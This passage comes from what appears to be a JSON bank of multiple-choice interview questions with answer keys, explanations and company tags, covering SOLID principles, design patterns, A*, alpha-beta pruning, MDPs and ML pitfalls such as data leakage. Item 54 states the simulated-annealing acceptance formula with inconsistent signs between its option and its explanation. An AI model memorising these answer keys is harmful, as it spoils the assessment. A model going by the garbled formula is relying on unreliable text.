    "scenario": "A payments microservice handles payments via a class with an `if-else` ladder:\n```java\npublic void processPayment(String method, double amount) {\n    if (method.equals(\"CREDIT_CARD\")) { ... }\n    else if (method.equals(\"PAYPAL\")) { ... }\n    else if (method.equals(\"CRYPTO\")) { ... }\n}\n```\nEvery time a new payment provider (e.g., Apple Pay) is introduced, developers must edit this existing class, risking regressions.",
    "question": "Which SOLID design principle is violated, and what design pattern resolves this cleanly?",
    "options": [
      {
        "id": "A",
        "text": "Open/Closed Principle (software entities should be open for extension, but closed for modification); resolve using the Strategy Pattern with a PaymentStrategy interface."
      },
      {
        "id": "B",
        "text": "Single Responsibility Principle; resolve by converting all methods to private static."
      },
      {
        "id": "C",
        "text": "Interface Segregation Principle; resolve by deleting the payment class."
      },
      {
        "id": "D",
        "text": "Law of Demeter; resolve by passing global database sessions."
      }
    ],
    "correctOption": "A",
    "explanation": "The Open/Closed Principle states that code should be extendable without modifying existing verified code. The Strategy Pattern defines a common `PaymentStrategy` interface. New payment methods are added simply by creating new classes implementing the interface, leaving existing classes untouched.",
    "keyTakeaway": "Adhere to the Open/Closed Principle by using polymorphism and Strategy Pattern instead of branching if-else ladders.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Zoho",
      "Accenture"
    ],
    "tags": [
      "solid",
      "open-closed-principle",
      "strategy-pattern",
      "oops"
    ]
  },
  {
    "id": 42,
    "topic": "OOPS",
    "subtopic": "Multiple Inheritance & Default Methods",
    "difficulty": "Intermediate",
    "scenario": "In Java 8+, Interface `A` and Interface `B` both define a `default void display() { ... }` method with different implementations. A class `C` implements both `A` and `B` without overriding `display()`.",
    "question": "What happens when the code is compiled?",
    "options": [
      {
        "id": "A",
        "text": "Class C automatically inherits the implementation from Interface A because it was declared first: `implements A, B`."
      },
      {
        "id": "B",
        "text": "Compilation error occurs due to duplicate default methods; Class C must explicitly override `display()` and resolve ambiguity (e.g., `A.super.display()`)."
      },
      {
        "id": "C",
        "text": "The JVM chooses the method with the smaller bytecode size."
      },
      {
        "id": "D",
        "text": "Interface B's method silently overrides Interface A's method."
      }
    ],
    "correctOption": "B",
    "explanation": "To prevent the classic 'Diamond Problem' of multiple inheritance, Java requires the implementing class to explicitly override the conflicting default method and specify which interface implementation to invoke (e.g. `A.super.display()`) or provide a new implementation. Leaving it unresolved causes a compiler error.",
    "keyTakeaway": "Conflicting interface default methods must be explicitly resolved in the implementing class to eliminate diamond ambiguity.",
    "companies": [
      "Oracle",
      "Amazon",
      "Infosys",
      "Cognizant"
    ],
    "tags": [
      "oops",
      "diamond-problem",
      "default-methods",
      "java"
    ]
  },
  {
    "id": 43,
    "topic": "OOPS",
    "subtopic": "Polymorphism & Dynamic Dispatch",
    "difficulty": "Beginner",
    "scenario": "Consider the following Java code:\n```java\nclass Animal { void sound() { System.out.print(\"Animal \"); } }\nclass Dog extends Animal { void sound() { System.out.print(\"Bark \"); } }\n\nAnimal a = new Dog();\na.sound();\n```",
    "question": "Which method is invoked at runtime and why?",
    "options": [
      {
        "id": "A",
        "text": "Animal.sound() because the reference type is Animal (Static Binding)."
      },
      {
        "id": "B",
        "text": "Dog.sound() because the actual object instance in memory is Dog (Dynamic Method Dispatch via vtable)."
      },
      {
        "id": "C",
        "text": "Both methods execute sequentially."
      },
      {
        "id": "D",
        "text": "A runtime ClassCastException is thrown."
      }
    ],
    "correctOption": "B",
    "explanation": "Java resolves instance method calls at runtime using Dynamic Method Dispatch based on the actual object type in the heap (`new Dog()`), not the compile-time reference type (`Animal a`). The JVM looks up the method in the object's virtual method table (`vtable`).",
    "keyTakeaway": "Runtime polymorphism (overriding) invokes methods based on the underlying object type in memory via dynamic dispatch.",
    "companies": [
      "TCS",
      "Accenture",
      "Wipro",
      "Infosys"
    ],
    "tags": [
      "polymorphism",
      "dynamic-dispatch",
      "vtable",
      "overriding"
    ]
  },
  {
    "id": 44,
    "topic": "OOPS",
    "subtopic": "Composition vs Inheritance",
    "difficulty": "Intermediate",
    "scenario": "In a logistics application, an engineer wants to build an `InstrumentedHashSet` that counts total elements added. They inherit from Java's `HashSet<E>` and override `add()` to increment count, and `addAll()` to increment count by collection size and call `super.addAll()`. When inserting 3 items via `addAll()`, the count incorrectly records 6.",
    "question": "Why did inheritance fail (the Brittle Base Class Problem), and how does Composition solve it?",
    "options": [
      {
        "id": "A",
        "text": "`HashSet.addAll()` internally calls `add()`, causing double counting. Composition solves this by wrapping an internal `Set` instance and delegating calls, avoiding hidden base-class implementation dependencies."
      },
      {
        "id": "B",
        "text": "Java collections cannot be subclassed."
      },
      {
        "id": "C",
        "text": "The JVM multi-threaded the addition."
      },
      {
        "id": "D",
        "text": "The count variable overflowed."
      }
    ],
    "correctOption": "A",
    "explanation": "Inheritance exposes subclasses to the internal implementation details of parent classes. `HashSet.addAll()` internally iterates and calls its own `add()` method, causing the subclass override to increment the count twice. Favoring Composition (wrapping a private `Set` and delegating) prevents coupling to internal parent method chains.",
    "keyTakeaway": "Prefer composition over inheritance to prevent brittle base class bugs caused by unexpected parent class self-calls.",
    "companies": [
      "Google",
      "Amazon",
      "Microsoft",
      "Zoho"
    ],
    "tags": [
      "composition-over-inheritance",
      "brittle-base-class",
      "design-principles",
      "oops"
    ]
  },
  {
    "id": 45,
    "topic": "OOPS",
    "subtopic": "Singleton Pattern & Double-Checked Locking",
    "difficulty": "Advanced",
    "scenario": "A developer writes a thread-safe Singleton:\n```java\npublic class DatabaseConnection {\n    private static volatile DatabaseConnection instance;\n    private DatabaseConnection() {}\n    public static DatabaseConnection getInstance() {\n        if (instance == null) {\n            synchronized (DatabaseConnection.class) {\n                if (instance == null) {\n                    instance = new DatabaseConnection();\n                }\n            }\n        }\n        return instance;\n    }\n}\n```",
    "question": "Why is the `volatile` modifier strictly mandatory on the `instance` variable in this Double-Checked Locking pattern?",
    "options": [
      {
        "id": "A",
        "text": "To prevent CPU instruction reordering during `new DatabaseConnection()` (allocating memory -> writing reference to instance -> executing constructor), which could allow another thread to see a partially constructed non-null object."
      },
      {
        "id": "B",
        "text": "To serialize database queries across the network."
      },
      {
        "id": "C",
        "text": "Because synchronized blocks cannot read non-volatile variables."
      },
      {
        "id": "D",
        "text": "To allow the object to be garbage collected when not in use."
      }
    ],
    "correctOption": "A",
    "explanation": "Without `volatile`, the JVM and CPU can reorder the instructions for `instance = new DatabaseConnection()` such that the memory pointer is assigned to `instance` BEFORE the constructor finishes executing. A concurrent thread executing the first `if (instance == null)` check sees a non-null reference and attempts to use an uninitialized object.",
    "keyTakeaway": "Double-Checked Locking requires volatile to establish a happens-before relationship and prevent instruction reordering bugs.",
    "companies": [
      "Amazon",
      "Google",
      "Microsoft",
      "Goldman Sachs"
    ],
    "tags": [
      "singleton",
      "double-checked-locking",
      "instruction-reordering",
      "concurrency"
    ]
  },
  {
    "id": 46,
    "topic": "OOPS",
    "subtopic": "Factory Method vs Abstract Factory",
    "difficulty": "Intermediate",
    "scenario": "A cross-platform desktop UI library needs to support Mac and Windows themes. On Mac, it must generate a MacButton and MacCheckbox. On Windows, it must generate a WindowsButton and WindowsCheckbox. The system must guarantee that a MacButton is never mixed with a WindowsCheckbox in the same UI view.",
    "question": "Which creational design pattern is designed specifically to produce families of related or dependent objects without specifying their concrete classes?",
    "options": [
      {
        "id": "A",
        "text": "Abstract Factory Pattern"
      },
      {
        "id": "B",
        "text": "Prototype Pattern"
      },
      {
        "id": "C",
        "text": "Decorator Pattern"
      },
      {
        "id": "D",
        "text": "Adapter Pattern"
      }
    ],
    "correctOption": "A",
    "explanation": "Abstract Factory defines an interface for creating families of related products (`createButton()`, `createCheckbox()`). Concrete factories (`MacFactory`, `WindowsFactory`) ensure that the resulting widgets are consistent with each other, enforcing family compatibility across the application.",
    "keyTakeaway": "Use Abstract Factory to instantiate families of related products, guaranteeing consistent component sets across environments.",
    "companies": [
      "Microsoft",
      "Apple",
      "Payoda",
      "TCS"
    ],
    "tags": [
      "abstract-factory",
      "design-patterns",
      "oops",
      "creational"
    ]
  },
  {
    "id": 47,
    "topic": "OOPS",
    "subtopic": "Liskov Substitution Principle (LSP)",
    "difficulty": "Intermediate",
    "scenario": "In a geometry drawing application, a developer creates a `Rectangle` class with `setWidth()` and `setHeight()`. Later, they create a `Square` subclass where setting width automatically sets height to match. A test function `verifyArea(Rectangle r)` sets width to 5 and height to 4, expecting an area of 20, but fails with area 16 when passed an instance of `Square`.",
    "question": "Which SOLID principle did this inheritance hierarchy violate?",
    "options": [
      {
        "id": "A",
        "text": "Liskov Substitution Principle (LSP): Subtypes must be substitutable for their base types without altering the correctness of the program."
      },
      {
        "id": "B",
        "text": "Interface Segregation Principle"
      },
      {
        "id": "C",
        "text": "Single Responsibility Principle"
      },
      {
        "id": "D",
        "text": "Dependency Inversion Principle"
      }
    ],
    "correctOption": "A",
    "explanation": "Liskov Substitution Principle dictates that if S is a subtype of T, objects of type T should be replaceable with objects of type S without breaking invariants. Because `Square` changes the post-condition behavior of `Rectangle` (mutating height when width is changed), it violates LSP despite mathematical intuition.",
    "keyTakeaway": "Subclasses must preserve base class behavioral contracts; if a subclass breaks parent invariants, it violates LSP.",
    "companies": [
      "Amazon",
      "Google",
      "Accenture",
      "Cognizant"
    ],
    "tags": [
      "lsp",
      "solid",
      "inheritance",
      "oops"
    ]
  },
  {
    "id": 48,
    "topic": "OOPS",
    "subtopic": "Observer Pattern & Memory Leaks",
    "difficulty": "Intermediate",
    "scenario": "A stock trading desktop client registers hundreds of price display panels as listeners on a singleton `MarketDataSubject`. When users close a panel tab, the UI is dismissed, but profiling shows RAM continuously climbing until an OOM occurs.",
    "question": "What common object-oriented anti-pattern (Lapsed Listener Problem) caused this memory leak, and what is the fix?",
    "options": [
      {
        "id": "A",
        "text": "The long-lived `MarketDataSubject` retains strong references to closed panel instances in its listener list, preventing GC; fix by unregistering on close or using `WeakReference` for listeners."
      },
      {
        "id": "B",
        "text": "Java UI components are never garbage collected by design."
      },
      {
        "id": "C",
        "text": "The CPU cache held references to the destroyed panels."
      },
      {
        "id": "D",
        "text": "The Singleton pattern corrupts the JVM heap."
      }
    ],
    "correctOption": "A",
    "explanation": "The Lapsed Listener Problem occurs in the Observer pattern when an observer registers with a subject with a longer lifecycle. The subject's strong reference keeps the observer reachable in the GC root graph, preventing memory reclamation. Observers must unregister when destroyed, or subjects should store `WeakReference<Observer>`.",
    "keyTakeaway": "Always deregister event listeners or use weak references to prevent long-lived publishers from leaking subscriber memory.",
    "companies": [
      "Bloomberg",
      "Goldman Sachs",
      "Microsoft",
      "Zoho"
    ],
    "tags": [
      "observer-pattern",
      "memory-leak",
      "weak-references",
      "oops"
    ]
  },
  {
    "id": 49,
    "topic": "OOPS",
    "subtopic": "Dependency Inversion Principle (DIP)",
    "difficulty": "Beginner",
    "scenario": "A class `OrderService` directly instantiates its database dependency using `private MySQLDatabase db = new MySQLDatabase();` in its constructor. When switching to PostgreSQL, the entire `OrderService` class must be modified and recompiled.",
    "question": "How should this class be refactored to satisfy the Dependency Inversion Principle (DIP)?",
    "options": [
      {
        "id": "A",
        "text": "Have `OrderService` depend on an abstraction (`DatabaseInterface`), injecting the concrete implementation via constructor injection."
      },
      {
        "id": "B",
        "text": "Inherit `OrderService` from `MySQLDatabase`."
      },
      {
        "id": "C",
        "text": "Make all database methods public static in `MySQLDatabase`."
      },
      {
        "id": "D",
        "text": "Write a bash script to replace class names at runtime."
      }
    ],
    "correctOption": "A",
    "explanation": "The Dependency Inversion Principle states: High-level modules should not depend on low-level modules; both should depend on abstractions. Injecting a `DatabaseInterface` into `OrderService` allows swapping MySQL for PostgreSQL or mock databases for unit testing without altering `OrderService`.",
    "keyTakeaway": "Depend on abstractions rather than concrete classes; use constructor dependency injection to decouple components.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Capgemini",
      "Infosys"
    ],
    "tags": [
      "dip",
      "solid",
      "dependency-injection",
      "loose-coupling"
    ]
  },
  {
    "id": 50,
    "topic": "OOPS",
    "subtopic": "Structural Patterns (Adapter vs Decorator vs Facade)",
    "difficulty": "Intermediate",
    "scenario": "An e-commerce system has complex internal subsystems for Inventory, Tax Calculation, Shipping, and Billing. The frontend mobile app team requests a simple, single method `checkout(orderId)` that coordinates all these subsystems behind the scenes.",
    "question": "Which structural design pattern provides a simplified, unified high-level interface to a complex subsystem?",
    "options": [
      {
        "id": "A",
        "text": "Facade Pattern"
      },
      {
        "id": "B",
        "text": "Adapter Pattern"
      },
      {
        "id": "C",
        "text": "Bridge Pattern"
      },
      {
        "id": "D",
        "text": "Flyweight Pattern"
      }
    ],
    "correctOption": "A",
    "explanation": "The Facade Pattern provides a simple unified interface over a set of complex subsystems (Inventory, Tax, Shipping). An Adapter converts an existing incompatible interface into a target interface. A Decorator adds dynamic responsibilities without modifying original classes.",
    "keyTakeaway": "Facade provides a simplified high-level gateway to complex subsystem operations.",
    "companies": [
      "Amazon",
      "Google",
      "Freshworks",
      "TCS"
    ],
    "tags": [
      "facade-pattern",
      "adapter",
      "decorator",
      "structural-patterns"
    ]
  },
  {
    "id": 51,
    "topic": "Artificial Intelligence",
    "subtopic": "A* Search & Heuristic Admissibility",
    "difficulty": "Intermediate",
    "scenario": "An autonomous delivery robot navigates a grid map using the A* Search algorithm with heuristic `h(n)`. In field testing, the robot frequently chooses a longer sub-optimal route over the true shortest path.",
    "question": "What property must the heuristic function `h(n)` satisfy to guarantee that A* Search always returns the optimal (shortest) path on a graph?",
    "options": [
      {
        "id": "A",
        "text": "Admissibility (never overestimating the true cost to reach the goal) and Consistency/Monotonicity."
      },
      {
        "id": "B",
        "text": "The heuristic must always equal zero (Breadth-First Search)."
      },
      {
        "id": "C",
        "text": "The heuristic must overestimate costs by at least 15% to prune branches."
      },
      {
        "id": "D",
        "text": "The heuristic must be non-linear and non-differentiable."
      }
    ],
    "correctOption": "A",
    "explanation": "A* is mathematically guaranteed to find the optimal shortest path if its heuristic `h(n)` is admissible (i.e. `h(n) <= h*(n)` where `h*` is the true minimal cost). If `h(n)` overestimates, A* may discard an optimal path because it prematurely appeared too costly.",
    "keyTakeaway": "An admissible heuristic never overestimates the actual distance to the goal, ensuring A* optimality.",
    "companies": [
      "Google",
      "Tesla",
      "Amazon Robotics",
      "Waymo"
    ],
    "tags": [
      "a-star",
      "heuristic-search",
      "admissibility",
      "pathfinding"
    ]
  },
  {
    "id": 52,
    "topic": "Artificial Intelligence",
    "subtopic": "Adversarial Search (Alpha-Beta Pruning)",
    "difficulty": "Advanced",
    "scenario": "A chess engine searches game trees using the Minimax algorithm with Alpha-Beta pruning to depth 6. With random move ordering, the engine searches 1,000,000 game states before selecting a move.",
    "question": "What is the theoretical search complexity reduction of Alpha-Beta pruning if moves are ordered perfectly (best moves evaluated first)?",
    "options": [
      {
        "id": "A",
        "text": "From O(b^d) down to O(b^(d/2)), effectively doubling the search depth in the same compute time."
      },
      {
        "id": "B",
        "text": "From O(b^d) down to O(log d)."
      },
      {
        "id": "C",
        "text": "Pruning has zero effect on search tree size."
      },
      {
        "id": "D",
        "text": "It eliminates all minimax evaluations entirely."
      }
    ],
    "correctOption": "A",
    "explanation": "With optimal move ordering (evaluating killer/best moves first), Alpha-Beta pruning prunes maximum branches, reducing effective branching factor from `b` to `sqrt(b)`. Its time complexity drops from O(b^d) to O(b^(d/2)), enabling game engines to search twice as deep in the same amount of time.",
    "keyTakeaway": "Alpha-Beta pruning with optimal move ordering halves effective search depth exponent to O(b^(d/2)).",
    "companies": [
      "DeepMind",
      "IBM",
      "Microsoft",
      "Payoda"
    ],
    "tags": [
      "minimax",
      "alpha-beta-pruning",
      "game-theory",
      "adversarial-search"
    ]
  },
  {
    "id": 53,
    "topic": "Artificial Intelligence",
    "subtopic": "Constraint Satisfaction Problems (CSP)",
    "difficulty": "Intermediate",
    "scenario": "An AI solver generates college timetable scheduling using Constraint Satisfaction Problems (CSP). Standard backtracking search suffers from excessive thrashing, exploring deep dead-end branches before detecting that a classroom has no available slots left.",
    "question": "Which inference technique detects future domain wipeouts immediately after assigning a variable by checking connected unassigned neighbors?",
    "options": [
      {
        "id": "A",
        "text": "Forward Checking / Arc Consistency (AC-3)"
      },
      {
        "id": "B",
        "text": "Simulated Annealing"
      },
      {
        "id": "C",
        "text": "Genetic Crossover"
      },
      {
        "id": "D",
        "text": "Depth-First Iterative Deepening"
      }
    ],
    "correctOption": "A",
    "explanation": "Forward Checking inspects remaining valid values in the domains of unassigned variables connected by constraints whenever a variable is assigned. If any domain becomes empty (wipeout), it backtracks immediately. Arc Consistency (AC-3) extends this across multi-hop constraint networks.",
    "keyTakeaway": "Forward Checking and AC-3 prune CSP search trees by filtering inconsistent domain values before descending dead-ends.",
    "companies": [
      "Amazon",
      "Google",
      "Infosys",
      "Deloitte"
    ],
    "tags": [
      "csp",
      "forward-checking",
      "arc-consistency",
      "backtracking"
    ]
  },
  {
    "id": 54,
    "topic": "Artificial Intelligence",
    "subtopic": "Local Search & Simulated Annealing",
    "difficulty": "Intermediate",
    "scenario": "A circuit design optimization algorithm attempts to minimize wiring length using standard Hill Climbing search. The algorithm consistently gets trapped in suboptimal local minima early in the process and terminates prematurely.",
    "question": "How does Simulated Annealing escape local minima traps during early stages of optimization?",
    "options": [
      {
        "id": "A",
        "text": "It accepts inferior moves with probability e^(-deltaE / T), where high initial temperature T permits exploration and gradually cools down to exploitation."
      },
      {
        "id": "B",
        "text": "It restarts from the goal state backwards."
      },
      {
        "id": "C",
        "text": "It converts the discrete graph into continuous neural weights."
      },
      {
        "id": "D",
        "text": "It doubles the hill climb gradient velocity."
      }
    ],
    "correctOption": "A",
    "explanation": "Simulated Annealing mimics metallurgical annealing. When a candidate move is worse (`deltaE < 0`), it is still accepted with probability `P = e^(deltaE / T)`. At high temperatures (early phase), the algorithm accepts bad moves frequently to bounce out of local minima; as `T` approaches 0, it acts as standard greedy gradient descent.",
    "keyTakeaway": "Simulated Annealing accepts downhill moves probabilistically based on temperature to escape local optima.",
    "companies": [
      "Intel",
      "NVIDIA",
      "Amazon",
      "IBM"
    ],
    "tags": [
      "simulated-annealing",
      "local-search",
      "optimization",
      "hill-climbing"
    ]
  },
  {
    "id": 55,
    "topic": "Artificial Intelligence",
    "subtopic": "Uninformed vs Informed Search",
    "difficulty": "Beginner",
    "scenario": "A navigation GPS system must calculate the shortest driving route between two cities on a road network where road segments have different distance costs (weights).",
    "question": "Which uninformed search algorithm is guaranteed to find the lowest-cost path on graphs with non-negative edge costs?",
    "options": [
      {
        "id": "A",
        "text": "Breadth-First Search (BFS)"
      },
      {
        "id": "B",
        "text": "Uniform-Cost Search (Dijkstra's Algorithm)"
      },
      {
        "id": "C",
        "text": "Depth-First Search (DFS)"
      },
      {
        "id": "D",
        "text": "Depth-Limited Search"
      }
    ],
    "correctOption": "B",
    "explanation": "BFS only guarantees shortest paths when all edges have identical unit weights (cost = 1). When edges have varying non-negative weights, Uniform-Cost Search (which expands nodes using a priority queue ordered by cumulative path cost `g(n)`) guarantees the minimum cost solution.",
    "keyTakeaway": "Uniform-Cost Search finds lowest-cost paths on weighted graphs by expanding nodes in order of cumulative cost.",
    "companies": [
      "Google",
      "Uber",
      "Apple Maps",
      "TCS"
    ],
    "tags": [
      "uniform-cost-search",
      "dijkstra",
      "graph-search",
      "bfs"
    ]
  },
  {
    "id": 56,
    "topic": "Artificial Intelligence",
    "subtopic": "Reinforcement Learning & Bellman Equation",
    "difficulty": "Advanced",
    "scenario": "In a Markov Decision Process (MDP) for an autonomous driving agent, the discount factor `gamma` is configured in the Bellman equation `V(s) = max_a sum [P(s'|s,a) * (R(s,a,s') + gamma * V(s'))]`.",
    "question": "What is the behavioral impact of setting `gamma = 0` versus `gamma = 0.99`?",
    "options": [
      {
        "id": "A",
        "text": "`gamma = 0` makes the agent completely myopic (considering only immediate rewards), while `gamma = 0.99` makes the agent farsighted (prioritizing long-term cumulative future rewards)."
      },
      {
        "id": "B",
        "text": "`gamma = 0` makes the agent explore 100% randomly."
      },
      {
        "id": "C",
        "text": "`gamma = 0.99` causes mathematical divergence to infinity."
      },
      {
        "id": "D",
        "text": "`gamma` has no effect on policy convergence."
      }
    ],
    "correctOption": "A",
    "explanation": "The discount factor `gamma` in [0, 1) weights the importance of future rewards. When `gamma = 0`, future state values `V(s')` are multiplied by 0, making the agent greedily prioritize instant reward. Values close to 1 ensure the agent accounts for actions that yield high rewards in distant future steps.",
    "keyTakeaway": "The discount factor gamma controls the trade-off between immediate gratification and long-term strategic returns in MDPs.",
    "companies": [
      "DeepMind",
      "Tesla",
      "OpenAI",
      "Microsoft"
    ],
    "tags": [
      "reinforcement-learning",
      "mdp",
      "bellman-equation",
      "discount-factor"
    ]
  },
  {
    "id": 57,
    "topic": "Artificial Intelligence",
    "subtopic": "Knowledge Representation & Inference",
    "difficulty": "Intermediate",
    "scenario": "An AI legal reasoning system uses First-Order Logic to infer rules. To prove a hypothesis `H` from Knowledge Base `KB`, the engine negates `H` (`not H`), adds it to `KB`, converts all formulas to Conjunctive Normal Form (CNF), and applies resolution until an empty clause is derived.",
    "question": "What standard logical proof technique is being employed?",
    "options": [
      {
        "id": "A",
        "text": "Proof by Resolution Refutation (Contradiction)"
      },
      {
        "id": "B",
        "text": "Inductive Learning"
      },
      {
        "id": "C",
        "text": "Abductive Reasoning"
      },
      {
        "id": "D",
        "text": "Modus Tollens elimination"
      }
    ],
    "correctOption": "A",
    "explanation": "Resolution Refutation proves `KB |= H` by showing that `KB and (not H)` is unsatisfiable. Repeatedly applying the resolution rule to CNF clauses produces new resolvents until a contradiction (the empty clause, box) is derived.",
    "keyTakeaway": "Resolution Refutation establishes logical entailment by proving the negated theorem leads to an empty clause contradiction.",
    "companies": [
      "IBM Watson",
      "Palantir",
      "Microsoft",
      "Accenture"
    ],
    "tags": [
      "first-order-logic",
      "resolution-refutation",
      "knowledge-representation",
      "cnf"
    ]
  },
  {
    "id": 58,
    "topic": "Artificial Intelligence",
    "subtopic": "Planning & State-Space",
    "difficulty": "Intermediate",
    "scenario": "An automated robotic warehouse uses PDDL (Planning Domain Definition Language) to plan pallet relocations. The state space contains millions of possible box combinations, causing forward state-space search to suffer from severe branch explosion.",
    "question": "Which search direction evaluates fewer irrelevant states when the goal state is specific and known (e.g., 'Box 104 on Loading Dock B')?",
    "options": [
      {
        "id": "A",
        "text": "Backward Search (Goal-Directed Regression Planning), which searches backwards from the goal state by only considering actions whose effects achieve a needed goal condition."
      },
      {
        "id": "B",
        "text": "Pure Random Walk."
      },
      {
        "id": "C",
        "text": "Exhaustive Depth-First Search with loop checking."
      },
      {
        "id": "D",
        "text": "Forward breadth search with unlimited depth."
      }
    ],
    "correctOption": "A",
    "explanation": "Regression Planning works backwards from the goal. By only considering operators that directly produce required preconditions, it ignores thousands of irrelevant forward actions (e.g. moving unrelated boxes elsewhere in the warehouse).",
    "keyTakeaway": "Backward regression planning avoids state-space explosion by only expanding actions relevant to satisfying goal conditions.",
    "companies": [
      "Amazon Robotics",
      "FedEx",
      "DHL",
      "Siemens"
    ],
    "tags": [
      "automated-planning",
      "pddl",
      "state-space",
      "regression-search"
    ]
  },
  {
    "id": 59,
    "topic": "Artificial Intelligence",
    "subtopic": "Genetic Algorithms & Premature Convergence",
    "difficulty": "Intermediate",
    "scenario": "A genetic algorithm optimizing aerodynamic wing structures converges in generation 5 to an identical population of mediocre wings and stops improving.",
    "question": "What is the primary cause of this premature convergence, and how is diversity restored?",
    "options": [
      {
        "id": "A",
        "text": "Loss of genetic diversity due to high selection pressure and insufficient mutation rate; fix by increasing the mutation probability or using tournament selection with lower pressure."
      },
      {
        "id": "B",
        "text": "Chromosomes are too long for RAM."
      },
      {
        "id": "C",
        "text": "Fitness functions must strictly be integers."
      },
      {
        "id": "D",
        "text": "Crossover must be completely disabled."
      }
    ],
    "correctOption": "A",
    "explanation": "Premature convergence occurs when super-fit individuals quickly dominate the gene pool before the search space is thoroughly explored. Raising the mutation rate introduces random new alleles, while fitness sharing or island models maintain diverse subpopulations.",
    "keyTakeaway": "Premature convergence in genetic algorithms is counteracted by increasing mutation and maintaining population diversity.",
    "companies": [
      "Airbus",
      "Boeing",
      "NASA",
      "Cognizant"
    ],
    "tags": [
      "genetic-algorithms",
      "mutation-rate",
      "premature-convergence",
      "optimization"
    ]
  },
  {
    "id": 60,
    "topic": "Artificial Intelligence",
    "subtopic": "Multi-Agent Systems & Nash Equilibrium",
    "difficulty": "Advanced",
    "scenario": "In an autonomous ride-sharing marketplace, two competing pricing bots set surge pricing simultaneously. Each bot seeks to maximize its own profit given the competitor's anticipated price.",
    "question": "What game-theoretic state is reached when neither agent can unilaterally change its pricing strategy to improve its own profit?",
    "options": [
      {
        "id": "A",
        "text": "Nash Equilibrium"
      },
      {
        "id": "B",
        "text": "Pareto Inefficiency"
      },
      {
        "id": "C",
        "text": "Zero-Sum Deadlock"
      },
      {
        "id": "D",
        "text": "Dominant Strategy Collapse"
      }
    ],
    "correctOption": "A",
    "explanation": "A Nash Equilibrium is a state in non-cooperative game theory where each player has chosen a strategy and no player has an incentive to unilaterally deviate from their chosen strategy, assuming all other players keep their strategies unchanged.",
    "keyTakeaway": "In a Nash Equilibrium, no participant can improve their payoff by unilaterally altering their choice.",
    "companies": [
      "Uber",
      "Lyft",
      "Google",
      "Amazon"
    ],
    "tags": [
      "game-theory",
      "nash-equilibrium",
      "multi-agent",
      "surge-pricing"
    ]
  },
  {
    "id": 61,
    "topic": "Machine Learning",
    "subtopic": "Evaluation Metrics on Imbalanced Data",
    "difficulty": "Intermediate",
    "scenario": "A bank trains a credit card fraud detection model on a dataset where 99.8% of transactions are legitimate and 0.2% are fraudulent. The baseline model achieves 99.8% classification accuracy, yet allows thousands of fraud cases to pass undetected.",
    "question": "Why is accuracy a misleading metric for imbalanced data, and which metric should guide model evaluation instead?",
    "options": [
      {
        "id": "A",
        "text": "A naive model predicting 'Legitimate' for every transaction achieves 99.8% accuracy. Evaluate using Precision, Recall, and the Precision-Recall AUC (PR-AUC) curve instead."
      },
      {
        "id": "B",
        "text": "Accuracy only works for regression problems."
      },
      {
        "id": "C",
        "text": "The learning rate was too high."
      },
      {
        "id": "D",
        "text": "Evaluate using Mean Absolute Error (MAE)."
      }
    ],
    "correctOption": "A",
    "explanation": "In severe class imbalance (99.8% negative vs 0.2% positive), a dummy classifier predicting the majority class trivially scores 99.8% accuracy while failing 100% of frauds. PR-AUC and Recall (Sensitivity) measure how many actual frauds were caught and how reliable positive alerts are.",
    "keyTakeaway": "On imbalanced datasets, accuracy is deceptive; prioritize Precision, Recall, F1-score, and PR-AUC.",
    "companies": [
      "Stripe",
      "Visa",
      "Mastercard",
      "Payoda"
    ],
    "tags": [
      "class-imbalance",
      "precision-recall",
      "pr-auc",
      "fraud-detection"
    ]
  },
  {
    "id": 62,
    "topic": "Machine Learning",
    "subtopic": "Bias-Variance Tradeoff & Learning Curves",
    "difficulty": "Intermediate",
    "scenario": "During model training, the training loss steadily drops to near zero, while the validation loss drops initially and then steeply rises as epochs increase.",
    "question": "What is occurring, and what is the diagnosis in terms of the Bias-Variance tradeoff?",
    "options": [
      {
        "id": "A",
        "text": "High Bias (Underfitting); the model is too simple."
      },
      {
        "id": "B",
        "text": "High Variance (Overfitting); the model is memorizing training noise and failing to generalize to unseen validation data."
      },
      {
        "id": "C",
        "text": "The model has achieved global convergence."
      },
      {
        "id": "D",
        "text": "The dataset contains no features."
      }
    ],
    "correctOption": "B",
    "explanation": "Divergence where training error approaches 0 while validation error climbs is the hallmark of High Variance (Overfitting). The model memorizes training set peculiarities and noise rather than generalizable underlying patterns. Mitigate using Dropout, L2 regularization, early stopping, or more training data.",
    "keyTakeaway": "Diverging training and validation loss curves indicate high variance (overfitting); apply regularization or early stopping.",
    "companies": [
      "Google",
      "Amazon",
      "Meta",
      "Microsoft"
    ],
    "tags": [
      "bias-variance",
      "overfitting",
      "learning-curves",
      "validation-loss"
    ]
  },
  {
    "id": 63,
    "topic": "Machine Learning",
    "subtopic": "Data Preprocessing & Data Leakage",
    "difficulty": "Advanced",
    "scenario": "A junior data scientist applies `StandardScaler().fit_transform(X)` to the entire dataset of 100,000 rows. Afterward, they perform `train_test_split(X, y, test_size=0.2)`. Cross-validation scores look stellar, but production performance degrades significantly.",
    "question": "What critical data preparation error was committed?",
    "options": [
      {
        "id": "A",
        "text": "Data Leakage: Information (mean and variance) from the test set leaked into the training set during scaling. They must split first, then run `fit_transform` on train data only, and `transform` on test data."
      },
      {
        "id": "B",
        "text": "StandardScaler can only be used on boolean features."
      },
      {
        "id": "C",
        "text": "The test size must always be exactly 50%."
      },
      {
        "id": "D",
        "text": "Features should never be scaled before training."
      }
    ],
    "correctOption": "A",
    "explanation": "Data leakage occurs when data outside the training set influences the model. By fitting the scaler on the full dataset, test set means and standard deviations leak into the training process, producing unrealistically optimistic validation metrics that collapse in production.",
    "keyTakeaway": "Always split data into train and test before fitting scalers, encoders, or imputers to prevent data leakage.",
    "companies": [
      "Amazon",
      "Uber",
      "Cognizant",
      "TCS"
    ],
    "tags": [
      "data-leakage",
      "feature-scaling",
      "train-test-split",
      "best-practices"
    ]
  },
  {
    "id": 64,
    "topic": "Machine Learning",
    "subtopic": "Regularization Techniques (L1 vs L2)",
    "difficulty": "Intermediate",
    "scenario": "A high-dimensional genomic dataset contains 50,000 features, but only an unknown small subset of 50 genes are biologically relevant to disease onset. The engineer needs a linear model that automatically performs feature selection by shrinking irrelevant coefficients strictly to zero.",
    "question": "Which regularization technique produces sparse weight vectors with exact zero coefficients?",
    "options": [
      {
        "id": "A",
        "text": "L1 Regularization (Lasso)"
      },
      {
        "id": "B",
        "text": "L2 Regularization (Ridge)"
      },
      {
        "id": "C",
        "text": "Dropout with rate 0.9"
      },
      {
        "id": "D",
